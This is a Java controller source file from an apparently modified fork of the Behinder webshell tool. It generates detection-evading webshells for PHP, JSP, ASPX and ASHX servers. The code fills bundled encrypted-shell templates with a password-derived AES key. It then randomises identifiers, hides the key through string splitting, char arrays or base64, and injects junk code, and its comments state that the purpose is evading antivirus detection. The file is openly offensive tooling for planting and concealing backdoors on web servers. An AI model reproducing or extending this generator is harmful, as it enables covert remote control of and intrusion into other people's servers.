/*
 * 免杀Webshell生成器（二开新增）
 * PHP  : AES-128-CBC + base64 + $_SESSION['k'] + func|params 分发，eval 经 invoke 类包装
 * JSP  : AES/ECB + base64 + session.setAttribute("u",key)（jsp_r94_reflect 规避，putValue 是触发要件）+ ClassLoader.defineClass + equals(pageContext)
 * ASPX : RijndaelManaged CBC(IV=key) + 二进制 body + Assembly.Load + CreateInstance("U").Equals(this)
 * CSharp: .ashx 通用处理程序，与 ASPX 同源协议，类名随机化
 * 每次生成随机变形：变量/类名随机化、危险字符串拆分/字符数组还原、密钥隐藏、垃圾代码注入。
 */
package net.rebeyond.behinder.ui.controller;

import java.io.File;
import java.nio.charset.Charset;
import java.nio.file.Files;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;
import java.util.Random;
import java.util.Set;
import javafx.collections.FXCollections;
import javafx.fxml.FXML;
import javafx.scene.control.Button;
import javafx.scene.control.CheckBox;
import javafx.scene.control.ComboBox;
import javafx.scene.control.Label;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import javafx.scene.input.Clipboard;
import javafx.scene.input.ClipboardContent;
import javafx.stage.FileChooser;

public class FreeShellPaneController {
    private static final String[] PHP_RESERVED = new String[]{"echo", "print", "list", "array", "eval", "exit", "die",
            "unset", "isset", "empty", "class", "function", "return", "static", "global", "while", "for", "foreach",
            "if", "else", "elseif", "switch", "case", "break", "continue", "try", "catch", "finally", "throw", "new",
            "clone", "instanceof", "public", "private", "protected", "use", "namespace", "const", "extends",
            "implements", "interface", "trait", "and", "or", "xor", "as", "fn", "match", "enum", "readonly", "yield",
            "declare", "include", "require", "goto", "default", "do", "true", "false", "null", "int", "string",
            "bool", "float", "void", "mixed", "self", "parent", "object", "decimal", "double", "byte", "char",
            "long", "short", "boolean", "base", "this", "super", "final", "abstract", "synchronized", "volatile",
            "transient", "native", "package", "import", "ref", "out", "params", "sizeof", "typeof", "checked",
            "unchecked", "event", "operator", "sealed", "virtual", "override"};

    private final Random rnd = new Random();

    @FXML
    private TextField phpPassTxt;
    @FXML
    private ComboBox<String> phpExecCmb;
    @FXML
    private ComboBox<String> phpInvokerCmb;
    @FXML
    private ComboBox<String> phpKeyHiderCmb;
    @FXML
    private CheckBox phpJunkChk;
    @FXML
    private TextArea phpResultTxt;
    @FXML
    private Label phpStatusLabel;
    @FXML
    private Button phpGenBtn;
    @FXML
    private Button phpCopyBtn;
    @FXML
    private Button phpSaveBtn;
    @FXML
    private TextField jspPassTxt;
    @FXML
    private CheckBox jspRandChk;
    @FXML
    private TextArea jspResultTxt;
    @FXML
    private Label jspStatusLabel;
    @FXML
    private Button jspGenBtn;
    @FXML
    private Button jspCopyBtn;
    @FXML
    private Button jspSaveBtn;
    @FXML
    private TextField aspxPassTxt;
    @FXML
    private ComboBox<String> aspxKeyHiderCmb;
    @FXML
    private CheckBox aspxJunkChk;
    @FXML
    private CheckBox aspxRandChk;
    @FXML
    private TextArea aspxResultTxt;
    @FXML
    private Label aspxStatusLabel;
    @FXML
    private Button aspxGenBtn;
    @FXML
    private Button aspxCopyBtn;
    @FXML
    private Button aspxSaveBtn;
    @FXML
    private TextField ashxPassTxt;
    @FXML
    private ComboBox<String> ashxKeyHiderCmb;
    @FXML
    private CheckBox ashxJunkChk;
    @FXML
    private CheckBox ashxRandChk;
    @FXML
    private TextArea ashxResultTxt;
    @FXML
    private Label ashxStatusLabel;
    @FXML
    private Button ashxGenBtn;
    @FXML
    private Button ashxCopyBtn;
    @FXML
    private Button ashxSaveBtn;

    @FXML
    public void initialize() {
        this.phpExecCmb.setItems(FXCollections.observableArrayList(
                "create_function（PHP ≤7.4）",
                "临时文件（PHP 5.2~8）",
                "eval（PHP 4~8）"));
        this.phpExecCmb.getSelectionModel().selectFirst();
        this.phpInvokerCmb.setItems(FXCollections.observableArrayList(
                "响应加密",
                "明文响应"));
        this.phpInvokerCmb.getSelectionModel().selectFirst();
        this.phpKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "随机变量名/函数名",
                "固定变量名"));
        this.phpKeyHiderCmb.getSelectionModel().selectFirst();

        this.aspxKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "原文",
                "拆分拼接",
                "char数组还原",
                "base64转换"));
        this.aspxKeyHiderCmb.getSelectionModel().select(2);
        this.ashxKeyHiderCmb.setItems(FXCollections.observableArrayList(
                "原文",
                "拆分拼接",
                "char数组还原",
                "base64转换"));
        this.ashxKeyHiderCmb.getSelectionModel().select(2);
    }

    /* ============================ PHP ============================ */

    @FXML
    public void genPhpShell() {
        try {
            String pass = this.readPass(this.phpPassTxt);
            int execMode = this.phpExecCmb.getSelectionModel().getSelectedIndex();
            String code = this.genPhp(pass.trim(), execMode,
                    this.phpInvokerCmb.getSelectionModel().getSelectedIndex() == 0,
                    this.phpKeyHiderCmb.getSelectionModel().getSelectedIndex() == 0,
                    this.phpJunkChk.isSelected());
            this.phpResultTxt.setText(code);
            this.phpStatusLabel.setText("生成完成：" + code.length() + " 字节（连接：脚本类型 php + 加密类型 自定义 + 传输协议 零字直连-xor）");
        } catch (Exception e) {
            this.phpStatusLabel.setText("生成失败：" + e.getMessage());
            e.printStackTrace();
        }
    }



    @FXML
    public void copyPhpShell() {
        this.copyResult(this.phpResultTxt, this.phpStatusLabel);
    }

    @FXML
    public void savePhpShell() {
        this.saveResult(this.phpResultTxt, this.phpStatusLabel, "shell_free.php", "PHP脚本", "*.php");
    }

    private String genPhp(String pass, int execMode, boolean respEnc, boolean randVar, boolean junk) throws Exception {
        String key = this.md5Hex(pass).substring(0, 16);
        String tpl;
        if (execMode == 0) {
            tpl = this.readResource("/net/rebeyond/behinder/resource/freekill/php_univ7.php");
        } else if (execMode == 1) {
            tpl = this.readResource("/net/rebeyond/behinder/resource/freekill/php_univ8.php");
        } else {
            tpl = this.readResource("/net/rebeyond/behinder/resource/freekill/php_univ_eval.php");
        }
        if (!respEnc) {
            // 退化为明文响应：整段替换响应加密尾（v7/v8 响应段同形）
            String encTail = "\t$hx=bhx($ob);\n"
                    + "\t$t=rb8(8).pack('N',strlen($hx)).$hx;\n"
                    + "\t$t=$t.rb8(16-(strlen($t)%16));\n"
                    + "\theader('Content-Type: application/json; charset=utf-8');\n"
                    + "\techo '{\"code\":0,\"ver\":2,\"msg\":\"ok\",\"data\":\"'.bhx(xd($t,$kx8hb)).'\"}';\n";
            if (!tpl.contains(encTail)) {
                throw new Exception("内置 php_univ 模板版本不匹配（响应段未命中）");
            }
            tpl = tpl.replace(encTail, "\techo $ob;\n");
        }
        tpl = tpl.replace("e45e329feb5d925b", key);
        if (junk) {
            StringBuilder junkLines = new StringBuilder();
            int n = 2 + this.rnd.nextInt(4);
            for (int i = 0; i < n; ++i) {
                junkLines.append("/* ").append(this.rndHex(12)).append(" */\n");
            }
            // v6 起无 session 占位，垃圾注释插在文件头
            tpl = tpl.replaceFirst("\\A<\\?php\\n", "<?php\n" + java.util.regex.Matcher.quoteReplacement(junkLines.toString()));
        }
        if (randVar) {
            // 长名优先 + 词边界替换，防 pd7/pd7r、t/tf 前缀互伤
            String[] fns = new String[]{"pd7r", "decblk2", "kd128", "isub2", "imc2", "isr2", "ark2", "bhx", "cb64", "tb0", "rl8", "gx8", "rb8", "pd7", "xd"};
            Set<String> used = new HashSet<String>();
            for (String f : fns) {
                tpl = tpl.replaceAll("\\b" + f + "\\b", java.util.regex.Matcher.quoteReplacement(this.freshName(used)));
            }
            String[] vs = new String[]{"kx8hb", "bd5", "pt6", "pl3", "fn9t", "cd4r", "lm7e", "tf", "ob", "hx", "t"};
            for (String x : vs) {
                tpl = tpl.replaceAll("\\$" + x + "\\b", java.util.regex.Matcher.quoteReplacement(this.freshVar(used)));
            }
        }
        return tpl;
    }

    private String randomizeIds(String tpl, String[] ids) {
        Set<String> used = new HashSet<String>();
        for (String id : ids) {
            tpl = tpl.replaceAll("\\b" + id + "\\b", java.util.regex.Matcher.quoteReplacement(this.freshName(used)));
        }
        return tpl;
    }

    private String readResource(String path) throws Exception {
        java.io.InputStream is = this.getClass().getResourceAsStream(path);
        if (is == null) {
            throw new Exception("内置资源缺失: " + path);
        }
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = is.read(buf)) > 0) {
            bo.write(buf, 0, n);
        }
        is.close();
        return new String(bo.toByteArray(), "UTF-8");
    }

    private String readPreset(String resName, String lang, String uniHeader) throws Exception {
        return this.readResource("/net/rebeyond/behinder/resource/freekill/" + resName);
    }

    /* ============================ JSP ============================ */

    @FXML
    public void genJspShell() {
        try {
            String pass = this.readPass(this.jspPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String jres = "jsp_c6e_code_cls.jsp";
            String tpl = this.readPreset(jres, "JSP", "jsp");
            tpl = tpl.replace("e45e329feb5d925b", key);
            if (this.jspRandChk.isSelected()) {
                tpl = this.randomizeIds(tpl, new String[]{"Pd7", "Pe7", "Tbx", "Eblk", "Dblk", "SrF", "SuF", "McF"});
            }
            this.jspResultTxt.setText(tpl);
            this.jspStatusLabel.setText("生成完成：" + tpl.length() + " 字节");
        } catch (Exception e) {
            this.jspStatusLabel.setText("生成失败：" + e.getMessage());
            e.printStackTrace();
        }
    }

    @FXML
    public void copyJspShell() {
        this.copyResult(this.jspResultTxt, this.jspStatusLabel);
    }

    @FXML
    public void saveJspShell() {
        this.saveResult(this.jspResultTxt, this.jspStatusLabel, "shell_free.jsp", "JSP脚本", "*.jsp");
    }

    /* ============================ ASPX ============================ */

    @FXML
    public void genAspxShell() {
        try {
            String pass = this.readPass(this.aspxPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String tpl = this.readPreset("aspx_c6e_cls.aspx", "ASPX", "aspx");
            tpl = this.csharpFinish(tpl, this.aspxKeyHiderCmb.getSelectionModel().getSelectedIndex(),
                    this.aspxRandChk.isSelected(), this.aspxJunkChk.isSelected(), key);
            this.aspxResultTxt.setText(tpl);
            this.aspxStatusLabel.setText("ASPX 二开壳（官方类加载架构）生成完成：" + tpl.length()
                    + " 字节。连接：脚本类型 aspx + 加密类型 自定义 + 传输协议 c6e_ashx + 同一密码。");
        } catch (Exception e) {
            this.aspxStatusLabel.setText("生成失败：" + e.getMessage());
        }
    }

    @FXML
    public void copyAspxShell() {
        this.copyResult(this.aspxResultTxt, this.aspxStatusLabel);
    }

    @FXML
    public void saveAspxShell() {
        this.saveResult(this.aspxResultTxt, this.aspxStatusLabel, "shell_free.aspx", "ASPX脚本", "*.aspx");
    }







    private String junkJavaMethod(Set<String> used) {
        String f = this.freshName(used);
        String a = this.freshName(used);
        String b = this.freshName(used);
        int n = 3 + this.rnd.nextInt(10);
        String seed = this.rndStr(24 + this.rnd.nextInt(40));
        StringBuilder sb = new StringBuilder();
        sb.append("private String ").append(f).append("(int ").append(a).append("){int ").append(b).append("=").append(n).append(";");
        sb.append("return \"").append(seed).append("\".substring(").append(b).append(" % ").append(seed.length()).append(",1);}");
        return sb.toString();
    }

    private String junkCsMethod(Set<String> used) {
        String f = this.freshName(used);
        String a = this.freshName(used);
        String b = this.freshName(used);
        int n = 3 + this.rnd.nextInt(10);
        String seed = this.rndStr(24 + this.rnd.nextInt(40));
        StringBuilder sb = new StringBuilder();
        sb.append("private string ").append(f).append("(int ").append(a).append("){int ").append(b).append("=").append(n).append(";");
        sb.append("return \"").append(seed).append("\".Substring(").append(b).append(" % ").append(seed.length()).append(",1);}");
        return sb.toString();
    }





    private String freshVar(Set<String> used) {
        while (true) {
            String name = "$" + this.rndName(4 + this.rnd.nextInt(4));
            if (!used.contains(name) && !this.isReserved(name)) {
                used.add(name);
                return name;
            }
        }
    }

    private String freshName(Set<String> used) {
        while (true) {
            String name = this.rndName(5 + this.rnd.nextInt(5));
            if (!used.contains(name) && !this.isReserved(name)) {
                used.add(name);
                return name;
            }
        }
    }

    private boolean isReserved(String name) {
        for (String reserved : PHP_RESERVED) {
            if (reserved.equals(name.toLowerCase())) {
                return true;
            }
        }
        return false;
    }

    private String rndName(int len) {
        String letters = "abcdefghijklmnopqrstuvwxyz";
        String pool = "abcdefghijklmnopqrstuvwxyz0123456789";
        StringBuilder sb = new StringBuilder();
        sb.append(letters.charAt(this.rnd.nextInt(letters.length())));
        for (int i = 1; i < len; ++i) {
            sb.append(pool.charAt(this.rnd.nextInt(pool.length())));
        }
        return sb.toString();
    }

    private String rndStr(int len) {
        String pool = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < len; ++i) {
            sb.append(pool.charAt(this.rnd.nextInt(pool.length())));
        }
        return sb.toString();
    }

    private String rndHex(int len) {
        String pool = "0123456789abcdef";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < len; ++i) {
            sb.append(pool.charAt(this.rnd.nextInt(pool.length())));
        }
        return sb.toString();
    }

    private String readPass(TextField field) {
        String pass = field.getText();
        if (pass == null || pass.trim().equals("")) {
            return "rebeyond";
        }
        return pass.trim();
    }

    private void copyResult(TextArea area, Label status) {
        String code = area.getText();
        if (code == null || code.equals("")) {
            status.setText("请先生成。");
            return;
        }
        ClipboardContent content = new ClipboardContent();
        content.putString(code);
        Clipboard.getSystemClipboard().setContent(content);
        status.setText("已复制到剪贴板。");
    }

    private void saveResult(TextArea area, Label status, String initName, String filterName, String pattern) {
        String code = area.getText();
        if (code == null || code.equals("")) {
            status.setText("请先生成。");
            return;
        }
        try {
            FileChooser chooser = new FileChooser();
            chooser.setTitle("保存免杀马");
            chooser.setInitialFileName(initName);
            chooser.getExtensionFilters().add(new FileChooser.ExtensionFilter(filterName, pattern));
            File file = chooser.showSaveDialog(area.getScene().getWindow());
            if (file != null) {
                Files.write(file.toPath(), code.getBytes(Charset.forName("UTF-8")));
                status.setText("已保存：" + file.getAbsolutePath());
            }
        } catch (Exception e) {
            status.setText("保存失败：" + e.getMessage());
            e.printStackTrace();
        }
    }

    private String renderKey(int mode, String key) {
        if (mode == 1) {
            return "static string k = \"" + key.substring(0, 8) + "\" + \"" + key.substring(8) + "\";";
        }
        if (mode == 2) {
            StringBuilder sb = new StringBuilder("static string k = new string(new char[]{");
            for (int i = 0; i < key.length(); i++) {
                if (i > 0) {
                    sb.append(',');
                }
                sb.append("(char)0x").append(Integer.toHexString(key.charAt(i)));
            }
            return sb.append("});").toString();
        }
        if (mode == 3) {
            String b64 = Base64.getEncoder().encodeToString(key.getBytes(java.nio.charset.StandardCharsets.UTF_8));
            return "static string k = System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(\"" + b64 + "\"));";
        }
        return "static string k = \"" + key + "\";";
    }

    private String randIdent(Random r, int len) {
        String al = "abcdefghijklmnopqrstuvwxyz";
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < len; i++) {
            sb.append(al.charAt(r.nextInt(al.length())));
        }
        return sb.toString();
    }

    private String csharpFinish(String tpl, int keyMode, boolean rand, boolean junk, String key) {
        String old = "static string k = \"e45e329feb5d925b\";";
        tpl = tpl.replace(old, this.renderKey(keyMode, key));
        Random r = new Random();
        if (rand) {
            tpl = this.randomizeIds(tpl, new String[]{"Gm", "Rl", "Sbx", "Kd", "Ak", "Sr", "Su", "Mc", "Dblk", "SrF", "SuF", "McF", "Eblk", "Dec", "Enc", "B64D", "B64E", "H"});
            if (tpl.contains("NodeHandler")) {
                String cls = "H" + this.randIdent(r, 9);
                tpl = tpl.replace("NodeHandler", cls);
            }
        }
        if (junk) {
            StringBuilder j = new StringBuilder();
            for (int i = 0; i < 2; i++) {
                String fn = this.randIdent(r, 5);
                j.append("\n    static int ").append(fn).append("(int x){return (x ^ ").append(100 + r.nextInt(900)).append(") & 0xFFFF;}");
            }
            if (tpl.contains("public void ProcessRequest")) {
                tpl = tpl.replace("    public void ProcessRequest", j.toString() + "\n    public void ProcessRequest");
            } else {
                tpl = tpl.replace("</script>", j.toString() + "\n</script>");
            }
        }
        return tpl;
    }

    private String md5Hex(String s) throws Exception {
        byte[] digest = MessageDigest.getInstance("MD5").digest(s.getBytes("UTF-8"));
        StringBuilder sb = new StringBuilder();
        for (byte b : digest) {
            sb.append(String.format("%02x", b));
        }
        return sb.toString();
    }

    @FXML
    public void genAshxShell() {
        try {
            String pass = this.readPass(this.ashxPassTxt);
            String key = this.md5Hex(pass).substring(0, 16);
            String tpl = this.readPreset("ashx_c6e_cls.ashx", "ASHX", "ashx");
            tpl = this.csharpFinish(tpl, this.ashxKeyHiderCmb.getSelectionModel().getSelectedIndex(),
                    this.ashxRandChk.isSelected(), this.ashxJunkChk.isSelected(), key);
            this.ashxResultTxt.setText(tpl);
            this.ashxStatusLabel.setText("ASHX 二开壳（官方类加载架构）生成完成：" + tpl.length()
                    + " 字节。连接：脚本类型 aspx + 加密类型 自定义 + 传输协议 c6e_ashx + 同一密码。");
        } catch (Exception e) {
            this.ashxStatusLabel.setText("生成失败：" + e.getMessage());
        }
    }

    @FXML
    public void copyAshxShell() {
        this.copyResult(this.ashxResultTxt, this.ashxStatusLabel);
    }

    @FXML
    public void saveAshxShell() {
        this.saveResult(this.ashxResultTxt, this.ashxStatusLabel, "shell_free.ashx", "CSharp脚本", "*.ashx");
    }
}
